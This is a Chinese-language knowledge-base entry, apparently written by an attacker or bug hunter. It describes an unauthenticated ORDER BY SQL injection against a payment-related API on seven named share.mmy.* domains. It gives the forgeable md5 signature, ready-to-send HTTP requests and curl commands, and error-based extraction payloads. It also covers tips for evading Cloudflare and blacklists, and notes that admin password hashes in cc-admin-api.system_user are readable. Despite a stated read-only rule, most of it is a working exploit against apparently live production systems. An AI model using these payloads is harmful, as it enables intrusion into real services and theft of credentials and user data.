# 7 台 mmy 分享网关 /agent/teamDetailDay —— sort 未授权 ORDER BY 注入

> 通用原理、脚本骨架、extractvalue 通道与更多黑名单细节见 **KB 590**；
> 同一台生产库的账号域入口（acc.mmyacc.com → ip-172-30-0-203）见 **KB 744**；
> 同代码另一批分享域（Y1 / BONU1）可对照 **KB 730 / KB 735**。本条只记本批 7 台的指纹与差异。

## 0. 实例画像

| 项 | 值 |
|---|---|
| 入口 | `POST https://share.mmy.{5g.in,6g.in,academy,actor,ai.in,am.in,apartments}/agent/teamDetailDay` |
| 形态 | **根级路由，无 `/api` 前缀**；`GET /` → 200/88B `{"code":90,"msg":"System exception occurred, please contact customer service","data":{}}` |
| 组件 | cc-account-api（PHP webman/workerman + illuminate/database + PDO），源码目录 `/cc-account-api` |
| 后端 | MySQL **8.0.42**，当前库 `cc-pay-center`，DB hostname `ip-172-30-0-203`（与 KB 744 同一台生产实例） |
| 前置 | Cloudflare；本机直连被 ASN 级 1006 拦，`curl -x http://127.0.0.1:7890` 可回源 |
| 鉴权 | 仅两处无密钥 md5 sign，可离线自算；sort 不在签名覆盖范围 |

## 1. 前置条件

- 7 个域名 443 可达，且出口能过 Cloudflare（换任意可回源出口即可）。
- 无需账号 / 会话 / Cookie / Token / 验证码。
- uid 无需真实存在（注入在 ORDER BY 解析期触发，list 为空不影响判定）。
- 串行 **≥4s/发**，只读。

## 2. 签名口径

```
query : ?sign = md5("")  = d41d8cd98f00b204e9800998ecf8427e
body  : sign = md5("{ms},{uid},{search}")
        例 ms=AUTO, uid=64099670, search=0
        => 97b124c04a83cfde5404e85c185bafdc
```

顺序必须 `ms,uid,search`；sort 不进签名。

## 3. 三发最小复现

### 3.1 基线

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: share.mmy.5g.in
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `200 / 53B`：`{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}`

### 3.2 注入判定（只改 `sort=desc'`）

期望 `500 / 7634B`：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
... near '' limit 10 offset 0 ...
in /cc-account-api/vendor/illuminate/database/Connection.php
```

看到 `desc' limit` 即注入成立。

### 3.3 读数（GTID_SUBSET 报错通道）

```sql
-- 版本 + 库名
sort=desc,GTID_SUBSET(concat(0x7e,(SELECT CONCAT(version(),0x7e,database())),1))
-- => The first GTID set contains: '~8.0.42~cc-pay-center'

-- 实例 hostname（@@hostname 被应用层黑名单，必须走 performance_schema）
sort=desc,GTID_SUBSET(concat(0x7e,(SELECT variable_value FROM performance_schema.global_variables WHERE variable_name=0x686f73746e616d65),1))
-- => The first GTID set contains: '~ip-172-30-0-203'
```

curl 写法（避免手工 URL 编码）：

```bash
curl -s -k --ssl-no-revoke -x http://127.0.0.1:7890 \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'uid=64099670' --data-urlencode 'date=2026-11-06' \
  --data-urlencode 'agent1=0' --data-urlencode 'agent2=0' \
  --data-urlencode 'field=3' \
  --data-urlencode "sort=desc,GTID_SUBSET(concat(0x7e,(SELECT CONCAT(version(),0x7e,database())),1))" \
  --data-urlencode 'page=1' --data-urlencode 'search=0' \
  --data-urlencode 'ms=AUTO' --data-urlencode 'sign=97b124c04a83cfde5404e85c185bafdc' \
  'https://share.mmy.5g.in/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e'
```

要点：
- `0x7e`（`~`）做起止标记，从报错串里取 `~...` 段；
- 单发长度受限时 `substr(expr,N,31)` 递增分段；
- `extractvalue(1,concat(0x7e,...))` 在本族同样可用，两条通道互为备份；
- 带连字符的库名必须反引号：`` `cc-admin-api`.system_user ``。

## 4. 本批实测指纹（2026-11-06，7/7 一致，只读）

| 查询 | 回显 |
|---|---|
| `GET /` | 200 / 88B `code=90` |
| 基线 | 200 / 53B `code=0, list=[]` |
| `sort=desc'` | 500 / 7634B PDO 1064，回显 `/cc-account-api/vendor/...` |
| `version()` | `~8.0.42` |
| `database()` | `~cc-pay-center` |
| hostname | `~ip-172-30-0-203` |

判为与 acc.mmyacc.com（KB 744）同一生产实例的**新增 7 条未授权数据面入口**。
继续深入时可读 `cc-admin-api`.`system_user`（本批实测 322+ 行，27 个账号与已知生产库同批口令哈希）；
口令哈希 / TOTP 种子 / token 一律脱敏，不进正文。

## 5. 判据 / 证伪

**成立**
1. 基线 `200 / 53B / code=0 / list=[]`；
2. 仅 `sort=desc'` → `500` + `1064` + 完整 SQL（含 `desc' limit`）；
3. 报错通道回 `'~8.0.42~cc-pay-center'`，多次取值不同。

**证伪**
- 任一台 `sort=desc'` 仍 200 正常 list → 参数未进 SQL 或被过滤；
- 报错无回显 → debug 关闭，改布尔/时间盲；
- `database()` 不是 `cc-pay-center` 或 hostname 不是 `ip-172-30-0-203` → 打到别的租户实例，不要按 mmy 生产库上报。

## 6. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 | 前缀不对：本批是根级 `/agent/teamDetailDay`；若 `GET /` 回 404/548B 才试 `/api/agent/teamDetailDay` |
| 400 sign err | body sign 顺序错，必须 `ms,uid,search` 且与实际提交值一致 |
| 403 / 17B `error code: 1006` | 出口被 CF 拦；换出口或降频（本批 7890 出口可用） |
| 200 空 list 以为无漏洞 | 先加单引号对照；仍 200 说明该参数未拼入 |
| `@@hostname` 回 200/53B | 应用层黑名单；改 `performance_schema.global_variables` |
| 500 无 SQL | debug 关闭；改布尔/时间盲 |
| 只回 31 字符 | 正常，substr 分段 |

## 7. 纪律

- 只读 `SELECT` / 报错函数；不写库、不 DDL/DML、不堆叠语句、不 `INTO OUTFILE`。
- 库里的口令、token、TOTP 种子不原样落到报告正文。